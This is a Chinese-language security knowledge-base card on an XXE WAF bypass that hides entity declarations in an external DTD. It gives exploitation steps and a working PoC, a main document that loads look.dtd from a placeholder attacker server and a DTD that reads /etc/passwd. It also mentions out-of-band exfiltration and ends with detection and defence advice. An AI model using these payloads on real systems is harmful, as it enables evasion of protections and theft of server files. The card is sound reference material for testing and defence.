---
id: web-generic-xxe-waf-external-dtd-unknown-entity-bypass
title: XXE WAF 绕过：实体声明藏进外部 DTD（XXE inside XXE），WAF 不取链接文件只看到未定义实体
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-waf-external-dtd-unknown-entity-bypass
tags:
- web
- xxe
- waf-bypass
- external-dtd
- parameter-entity
- cdata
- unknown-entity
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T14:43:03+08:00'
  notes: 已对照原文全文与img03核对：外部DTD look.dtd中%start/%stuff/%end与attack实体、主文档%load;参数实体引用均与原文一致；WAF不取链接文件导致未知实体解析失败的原理一致；原文无受影响版本与CVE。
url: /docs/web/generic/xxe/web-generic-xxe-waf-external-dtd-unknown-entity-bypass/
draft: false
kb_aliases:
- XXE inside XXE 绕 WAF
- 外部 DTD 隐藏实体声明
- 未知实体绕过 WAF
- WAF 不读取外部 DTD
- 外部 DTD 绕过 WAF 的 XXE
---

## 一句话结论

成熟 WAF 通常不会去读取 XML 里引用的外部文件内容（避免 WAF 自己成为 SSRF/XXE 目标）；把真正的 `<!ENTITY>` 声明挪到攻击者服务器上的外部 DTD，主文档只留一个 WAF 解析不了的外部参数实体引用，WAF 看不到实体声明（还可能因未定义实体解析报错而放行），应用解析器却会取回外部 DTD 并把 `&attack;` 展开为文件内容。

## 原理

- 外部资源链接不只能写在文档正文，也可以写在 `<!DOCTYPE>` 里：`<!DOCTYPE msg [<!ENTITY % load SYSTEM "http://<attacker_server>/look.dtd">%load;]>`。
- 若 WAF 用自家的 XML 解析器预处理请求，但按"不读链接文件内容"的策略行事（否则 WAF 自身可能被 SSRF/XXE），它就看不到外部 DTD 中定义的实体；主文档里引用的 `&attack;` 对 WAF 而言是未定义实体，会令 WAF 的解析器报错——而很多 WAF 遇到"解析失败/格式非法"的文档会认为无威胁而放行，或根本解析不出可匹配的特征。
- 应用解析器则按 XML 规范去 `http://<attacker_server>/look.dtd` 取回 DTD，得到 `%start`、`%stuff`（`file:///etc/passwd`）、`%end` 以及 `<!ENTITY attack "%start;%stuff;%end;">`，`&attack;` 被替换为 `<![CDATA[...文件内容...]]>` 文本，实现带内读文件。
- 本质：WAF 检查的只是「主文档 + 不取回的外部引用」，与真正解析器「取回外部 DTD 再展开」的完整语义不同——即所谓 XXE inside XXE。

## 触发条件

- 应用解析用户可控 XML，且未禁用 DOCTYPE、外部参数实体与外部 DTD；
- WAF 以 XML 解析器做检查但不取回外部 DTD 内容，并且对含未定义实体/解析失败的文档不硬性拒绝；
- 目标能向攻击者服务器发起 HTTP 请求（加载外部 DTD），或能访问到攻击者可托管的 DTD；
- 主文档的「未知实体」形态要能被 WAF 侧接受（不同 WAF 行为不同）。

## 利用步骤

1. 在攻击者服务器放 `look.dtd`：
   ```xml
   <!ENTITY % start "<![CDATA[">
   <!ENTITY % stuff SYSTEM "file:///etc/passwd">
   <!ENTITY % end "]]>">
   <!ENTITY attack "%start;%stuff;%end;">
   ```
2. 提交主文档（正文只引用 `&attack;`，声明在外部 DTD 里）：
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE msg [<!ENTITY % load SYSTEM "http://<attacker_server>/look.dtd">%load;]>
   <msg>&attack;</msg>
   ```
3. WAF 只解析主文档，看不到 `attack` 的声明（`http://<attacker_server>/look.dtd` 不被取回）；应用解析器加载外部 DTD 后，`&attack;` 展开成 CDATA 包裹的 `/etc/passwd` 内容。
4. 若解析结果/报错/回显里能看到 `&attack;` 的内容即带内读到文件；如果无回显，把外部 DTD 中的声明改成参数实体 OOB 外带（把 `%file;` 拼进 URL）。
5. 外部 DTD 不可达时，改用其他能托管 DTD 的主机/协议（HTTP/FTP 等）。

## PoC

主文档：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE msg [<!ENTITY % load SYSTEM "http://<attacker_server>/look.dtd">%load;]>
<msg>&attack;</msg>
```

外部 DTD（`look.dtd`）：

```xml
<!ENTITY % start "<![CDATA[">
<!ENTITY % stuff SYSTEM "file:///etc/passwd">
<!ENTITY % end "]]>">
<!ENTITY attack "%start;%stuff;%end;">
```

## 变体与关联

- 变体：外部 DTD 放在攻击者 HTTP/FTP 服务器上；参数实体改名不影响原理；无回显时用参数实体把 `%stuff;` 拼进外带 URL（见 [[web-generic-xxe-oob-exfil]]）。
- 关联：[[web-generic-xxe-cdata-parameter-entity-wrap]]（同一 `%start;%stuff;%end;` CDATA 包裹骨架，用于读含特殊字符文件）、[[web-generic-xxe-oob-exfil]]（盲 XXE 外带骨架）、[[web-generic-xxe-waf-exotic-encoding-bypass]] 与 [[web-generic-xxe-waf-prolog-whitespace-padding-bypass]]（其它 XXE WAF 绕过卡）。
- 边界：WAF 取回并解析外部 DTD、或遇到未定义实体一律拒绝、或应用解析器禁用外部 DTD 时无效；目标不出网且没有可托管的 DTD 时无法加载。

## 检测与防御

- WAF 侧：遇到未定义实体不要直接中止/放行——让 WAF 的 XML 解析器在未知实体后继续解析并记录；更稳妥的是不依赖"预解析失败即放行"的策略，对解析失败的 XML 直接拒绝；
- 应用侧：解析器禁用 DOCTYPE / 外部通用与参数实体 / 外部 DTD（`disallow-doctype-decl`、`setExpandEntityReferences(false)`、`XMLConstants.FEATURE_SECURE_PROCESSING`、PHP `libxml_disable_entity_loader(true)` 等），并限制出网；
- 检测：请求体中出现 `<!ENTITY %` 且 `SYSTEM` 指向外部主机；`<!DOCTYPE` 内带 `%xxx;` 参数实体引用；主机向外请求 `.dtd`；响应/报错中出现 `<!ENTITY`/`SYSTEM`/`CDATA` 片段。
